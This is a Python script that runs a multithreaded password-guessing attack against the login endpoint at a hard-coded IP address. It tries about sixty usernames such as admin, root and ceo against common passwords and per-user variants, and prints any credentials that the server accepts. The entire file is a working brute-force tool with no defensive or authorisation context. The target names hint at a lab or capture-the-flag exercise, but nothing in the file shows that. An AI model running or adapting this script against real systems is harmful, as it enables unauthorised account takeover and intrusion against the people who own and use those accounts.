import concurrent.futures
import itertools
import requests

BASE_URL = "http://23.179.17.92:5000/login"
MAX_WORKERS = 25
TIMEOUT = 2.0

USERS = [
    "admin", "administrator", "root", "superadmin", "manager", "operator", "staff", "support", "service",
    "internal", "dev", "devops", "security", "analyst", "finance", "hr", "ceo", "cto", "cfo", "system",
    "api", "app", "bot", "monitor", "backup", "release", "build", "deploy", "campaign", "campaigncity",
    "preview", "linkpreview", "workspace", "secure", "vault", "user", "guest", "test", "demo", "john",
    "jane", "mike", "alex", "david", "peter", "paul", "kevin", "chris", "alice", "bob", "charlie", "abc",
    "abc123ef", "securevault", "vaultadmin", "svadmin", "internaladmin", "platform", "infra",
]

COMMON_PASSWORDS = [
    "password", "password123", "Password123", "Password@123", "P@ssw0rd", "P@ssw0rd123",
    "admin", "admin123", "admin@123", "Admin@123", "123456", "12345678", "qwerty", "letmein",
    "welcome", "Welcome123", "welcome@123", "changeme", "ChangeMe123", "test", "demo",
    "SecureVault", "SecureVault123", "SecureVault@123", "Vault@123", "Internal@123", "Campaign@123",
    "Aa1!aaaa", "Aa1!bbbb", "Abcd@1234", "Qwerty@123", "Summer2026!", "Spring2026!",
]


def build_passwords_for_user(user: str):
    variants = set(COMMON_PASSWORDS)
    variants.add(user)
    variants.add(user + "123")
    variants.add(user + "1234")
    variants.add(user + "@123")
    variants.add(user + "2026")
    variants.add(user.capitalize() + "@123")
    variants.add(user.capitalize() + "123")
    return sorted(variants)


def attempt(user: str, pwd: str):
    try:
        r = requests.post(BASE_URL, json={"username": user, "password": pwd}, timeout=TIMEOUT)
        if r.status_code == 200:
            return user, pwd, r.text
    except Exception:
        return None
    return None


def main():
    tasks = []
    for u in USERS:
        for p in build_passwords_for_user(u):
            tasks.append((u, p))

    print(f"TOTAL_ATTEMPTS={len(tasks)}")

    with concurrent.futures.ThreadPoolExecutor(max_workers=MAX_WORKERS) as ex:
        fut_to_cred = {ex.submit(attempt, u, p): (u, p) for u, p in tasks}
        done_count = 0
        for fut in concurrent.futures.as_completed(fut_to_cred):
            done_count += 1
            if done_count % 500 == 0:
                print(f"PROGRESS {done_count}/{len(tasks)}")
            res = fut.result()
            if res:
                u, p, body = res
                print("SUCCESS", u, p, body)
                return

    print("NO_SUCCESS")


if __name__ == "__main__":
    main()
